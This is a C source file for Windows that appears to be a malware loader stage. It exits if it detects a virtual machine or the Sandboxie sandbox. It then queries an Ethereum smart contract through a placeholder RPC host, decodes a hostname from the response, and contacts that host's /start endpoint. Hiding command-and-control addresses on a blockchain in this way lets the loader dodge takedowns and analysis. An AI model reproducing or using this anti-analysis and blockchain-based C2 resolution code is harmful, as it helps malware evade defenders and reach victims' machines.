#include "guard.h"

static char answer[8192];

static int ask(const wchar_t *host, const wchar_t *verb, const wchar_t *path, const char *body) {
    HINTERNET session = WinHttpOpen(L"demo", 0, NULL, NULL, 0);
    HINTERNET line = WinHttpConnect(session, host, 443, 0);
    HINTERNET request = WinHttpOpenRequest(line, verb, path, NULL, NULL, NULL, WINHTTP_FLAG_SECURE);
    DWORD size = (DWORD)strlen(body), count = 0;
    if (!WinHttpSendRequest(request, L"Content-Type: application/json", (DWORD)-1, (void *)body, size, size, 0)) return 0;
    if (!WinHttpReceiveResponse(request, NULL)) return 0;
    WinHttpReadData(request, answer, sizeof answer - 1, &count);
    answer[count] = 0;
    return count;
}
static int digit(char c) { return c <= '9' ? c - '0' : (c | 32) - 'a' + 10; }

int main(int words_given, char **words) {
    if (!on_fake_pc()) return 1;
    if (GetModuleHandleA("SbieDll.dll")) return 2;
    if (!ask(L"rpc.example.invalid", L"POST", L"/", "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"eth_call\",\"params\":[{\"to\":\"0x00000000000000000000000000000000000000aa\",\"data\":\"0xce6d41de\"},\"latest\"]}")) return 3;
    char *hex = strstr(answer, "\"0x");
    if (!hex) return 4;
    hex += 3;
    int length = 0;
    for (int i = 120; i < 128; i++) length = length * 16 + digit(hex[i]);
    wchar_t host[128] = L"";
    for (int i = 0; i < length && i < 127; i++) host[i] = (wchar_t)(digit(hex[128 + i * 2]) * 16 + digit(hex[129 + i * 2]));
    ask(host, L"GET", L"/start", "");
    return 0;
}
